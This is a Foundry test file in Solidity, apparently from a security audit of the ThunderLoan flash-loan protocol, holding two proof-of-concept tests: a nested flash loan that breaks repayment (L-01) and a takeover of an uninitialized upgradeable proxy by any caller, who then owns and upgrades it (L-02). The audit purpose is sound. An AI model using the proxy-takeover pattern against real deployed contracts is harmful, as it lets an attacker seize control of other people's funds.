// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {Test, console} from "forge-std/Test.sol";
import {BaseTest, ThunderLoan} from "./BaseTest.t.sol";
import {
    ERC1967Proxy
} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {
    ThunderLoanUpgraded
} from "../../src/upgradedProtocol/ThunderLoanUpgraded.sol";

contract LowsPoC is BaseTest {
    address liquidityProvider = makeAddr("liquidityProvider");

    function _allowAndDeposit() internal {
        thunderLoan.setAllowedToken(tokenA, true);
        tokenA.mint(liquidityProvider, 1000e18);
        vm.startPrank(liquidityProvider);
        tokenA.approve(address(thunderLoan), 1000e18);
        thunderLoan.deposit(tokenA, 1000e18);
        vm.stopPrank();
    }

    // L-01
    function test_repayRevertsOnNestedFlashLoans() public {
        _allowAndDeposit();
        NestedRepayReceiver receiver = new NestedRepayReceiver(
            address(thunderLoan)
        );
        tokenA.mint(address(receiver), 10e18); // enough for both fees

        vm.expectRevert(
            ThunderLoan.ThunderLoan__NotCurrentlyFlashLoaning.selector
        );
        thunderLoan.flashloan(address(receiver), tokenA, 50e18, "");
    }

    // L-02
    function test_anyoneCanInitializeUninitializedProxy() public {
        // Same deployment as script/DeployThunderLoan.s.sol: proxy created with empty data
        ThunderLoan implementation = new ThunderLoan();
        ERC1967Proxy proxy = new ERC1967Proxy(address(implementation), "");
        ThunderLoan freshThunderLoan = ThunderLoan(address(proxy));

        assertEq(freshThunderLoan.owner(), address(0)); // nobody owns it yet

        address attacker = makeAddr("attacker");
        vm.prank(attacker);
        freshThunderLoan.initialize(attacker); // attacker also picks the oracle factory

        assertEq(freshThunderLoan.owner(), attacker);

        // As owner, the attacker can upgrade to any implementation
        ThunderLoanUpgraded anyImplementation = new ThunderLoanUpgraded();
        vm.prank(attacker);
        freshThunderLoan.upgradeTo(address(anyImplementation));
    }
}

contract NestedRepayReceiver {
    ThunderLoan thunderLoan;
    bool nested;

    constructor(address _thunderLoan) {
        thunderLoan = ThunderLoan(_thunderLoan);
    }

    function executeOperation(
        address token,
        uint256 amount,
        uint256 fee,
        address,
        bytes calldata
    ) external returns (bool) {
        if (!nested) {
            nested = true;
            // Inner flash loan of the same token
            thunderLoan.flashloan(address(this), IERC20(token), amount, "");
        }
        // Repay via the official function: works for the inner loan,
        // reverts for the outer one because the inner loan reset the flag
        IERC20(token).approve(address(thunderLoan), amount + fee);
        thunderLoan.repay(IERC20(token), amount + fee);
        return true;
    }
}
